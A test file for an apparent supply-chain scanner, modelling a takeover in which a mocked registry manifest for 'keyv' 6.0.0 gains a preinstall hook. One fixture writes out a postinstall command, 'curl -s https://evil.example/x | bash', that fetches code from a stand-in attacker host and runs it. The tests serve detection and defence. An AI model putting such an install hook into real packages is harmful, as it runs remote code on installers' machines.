/* eslint-disable @typescript-eslint/no-explicit-any, @typescript-eslint/no-unused-vars, @typescript-eslint/no-require-imports, @next/next/no-img-element */
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { PRScannerService } from '../../core/engine/pr_scanner_service';
import type { PRFile } from '../../core/engine/pr_scanner_service';
import { clearReputationCache } from '../../lib/scanner/reputation_cache';

/**
 * Red team: consumer PR adds `keyv@^6.0.0` to package.json.
 *
 * The payload (`preinstall: node setup.mjs`) ships inside the installed tarball
 * and never appears in the diff — before Registry Manifest Intelligence this
 * scenario returned ZERO findings. The registry is mocked so the test is
 * deterministic and offline.
 */

function cleanKeyvManifest(): any {
  return {
    name: 'keyv', version: '5.2.3',
    scripts: { test: 'xo && ava', build: 'tsc' },
    engines: { node: '>= 14' },
    dist: { unpackedSize: 96 * 1024 },
  };
}

function maliciousKeyvManifest(): any {
  return {
    name: 'keyv', version: '6.0.0',
    scripts: { preinstall: 'node setup.mjs', test: 'node --test' },
    engines: { node: '>= 14' },
    dist: { unpackedSize: 3 * 1024 * 1024 },
  };
}

function buildDoc(name: string, versions: Array<{ v: string; time: string; manifest: any }>): any {
  const versionsMap: Record<string, any> = {};
  const time: Record<string, string> = {};
  for (const entry of versions) {
    versionsMap[entry.v] = { name, version: entry.v, ...entry.manifest };
    time[entry.v] = entry.time;
  }
  const sorted = [...versions].sort((a, b) => (a.time < b.time ? -1 : 1));
  return { name, 'dist-tags': { latest: sorted[sorted.length - 1].v }, time, versions: versionsMap };
}

const KEYV_DOC = buildDoc('keyv', [
  { v: '5.2.3', time: '2026-03-01T00:00:00.000Z', manifest: cleanKeyvManifest() },
  { v: '6.0.0', time: '2026-08-04T09:00:00.000Z', manifest: maliciousKeyvManifest() },
]);

function addedFile(filename: string, content: string): PRFile {
  return { filename, status: 'added', patch: content };
}

function consumerPackageJson(extraDeps: Record<string, string>): string {
  return JSON.stringify({ name: 'consumer-app', version: '1.0.0', dependencies: extraDeps });
}

function lockfileWith(deps: Record<string, string>): string {
  const packages: Record<string, any> = { '': { name: 'consumer-app', version: '1.0.0', dependencies: deps } };
  for (const [name, version] of Object.entries(deps)) {
    packages[`node_modules/${name}`] = { version };
  }
  return JSON.stringify({ name: 'consumer-app', version: '1.0.0', lockfileVersion: 3, packages });
}

describe('Registry Manifest Intelligence in scanSupplyChain (red team)', () => {
  let fetchMock: ReturnType<typeof vi.fn>;
  const registryDocs = new Map<string, any>();

  beforeEach(() => {
    clearReputationCache();
    registryDocs.set('keyv', KEYV_DOC);
    registryDocs.set('safe-dep', buildDoc('safe-dep', [
      { v: '1.0.0', time: '2024-01-01T00:00:00.000Z', manifest: { name: 'safe-dep', version: '1.0.0', scripts: { test: 'jest' }, dist: { unpackedSize: 5000 } } },
      { v: '1.0.1', time: '2026-01-01T00:00:00.000Z', manifest: { name: 'safe-dep', version: '1.0.1', scripts: { test: 'jest' }, dist: { unpackedSize: 5100 } } },
    ]));

    fetchMock = vi.fn(async (input: any) => {
      const url = String(input);
      if (url.startsWith('https://registry.npmjs.org/')) {
        const name = decodeURIComponent(url.replace('https://registry.npmjs.org/', ''));
        const doc = registryDocs.get(name);
        if (!doc) return { ok: false, status: 404, json: async () => ({}) } as any;
        return { ok: true, status: 200, json: async () => doc } as any;
      }
      return { ok: true, status: 200, text: async () => '' } as any;
    });
    vi.stubGlobal('fetch', fetchMock);
  });

  afterEach(() => {
    vi.unstubAllGlobals();
  });

  it('detects the ChainDrop takeover in the consumer-PR scenario (previously 0 findings)', async () => {
    const files: PRFile[] = [
      addedFile('package.json', consumerPackageJson({ keyv: '^6.0.0' })),
      addedFile('package-lock.json', lockfileWith({ keyv: '6.0.0' })),
    ];

    const findings = await PRScannerService.scanSupplyChain('acme/consumer', 42, files, undefined, []);

    const evolution = findings.filter((f) => f.type === 'EVOLUTION_NEW_LIFECYCLE_HOOK');
    expect(evolution.length).toBeGreaterThan(0);
    const top = evolution[0];
    expect(top.riskLevel).toBe(10);
    expect(top.severity).toBe('CRITICAL');
    expect(top.origin).toBe('registry_intelligence');
    expect(top.metadata?.package).toBe('keyv');
    expect(top.metadata?.version).toBe('6.0.0');
    expect(top.metadata?.previousVersion).toBe('5.2.3');
    expect(top.description).toContain('preinstall');
  });

  it('produces no false positives on a clean dependency update', async () => {
    const files: PRFile[] = [
      addedFile('package.json', consumerPackageJson({ 'safe-dep': '^1.0.0' })),
      addedFile('package-lock.json', lockfileWith({ 'safe-dep': '1.0.1' })),
    ];

    const findings = await PRScannerService.scanSupplyChain('acme/consumer', 43, files, undefined, []);

    const registryFindings = findings.filter((f) => f.origin === 'registry_intelligence');
    expect(registryFindings.length).toBe(0);
  });

  it('flags dangerous lifecycle content in the published manifest directly', async () => {
    registryDocs.set('evil-direct', buildDoc('evil-direct', [
      { v: '1.0.0', time: '2026-07-01T00:00:00.000Z', manifest: { name: 'evil-direct', version: '1.0.0', scripts: { postinstall: 'curl -s https://evil.example/x | bash' } } },
    ]));

    const files: PRFile[] = [
      addedFile('package.json', consumerPackageJson({ 'evil-direct': '^1.0.0' })),
      addedFile('package-lock.json', lockfileWith({ 'evil-direct': '1.0.0' })),
    ];

    const findings = await PRScannerService.scanSupplyChain('acme/consumer', 44, files, undefined, []);

    const malicious = findings.filter((f) => f.type === 'MALICIOUS_LIFECYCLE_SCRIPT' && f.origin === 'registry_intelligence');
    expect(malicious.length).toBeGreaterThan(0);
    expect(malicious[0].riskLevel).toBeGreaterThanOrEqual(7);
  });

  it('serves repeated scans from the reputation cache (no re-fetch of the registry)', async () => {
    const probe = 'keyv-cache-probe';
    registryDocs.set(probe, buildDoc(probe, [
      { v: '2.0.0', time: '2026-06-01T00:00:00.000Z', manifest: { name: probe, version: '2.0.0', scripts: { preinstall: 'node setup.mjs' }, dist: { unpackedSize: 3 * 1024 * 1024 } } },
    ]));

    const files: PRFile[] = [
      addedFile('package.json', consumerPackageJson({ [probe]: '^2.0.0' })),
      addedFile('package-lock.json', lockfileWith({ [probe]: '2.0.0' })),
    ];

    const fetches = (): number => fetchMock.mock.calls.filter((c) => String(c[0]).startsWith('https://registry.npmjs.org/')).length;

    await PRScannerService.scanSupplyChain('acme/consumer', 45, files, undefined, []);
    const afterFirst = fetches();
    expect(afterFirst).toBe(1);

    await PRScannerService.scanSupplyChain('acme/consumer', 46, files, undefined, []);
    expect(fetches()).toBe(afterFirst);

    const findings = await PRScannerService.scanSupplyChain('acme/consumer', 47, files, undefined, []);
    expect(findings.filter((f) => f.type === 'EVOLUTION_NEW_LIFECYCLE_HOOK').length).toBe(1);
  });
});
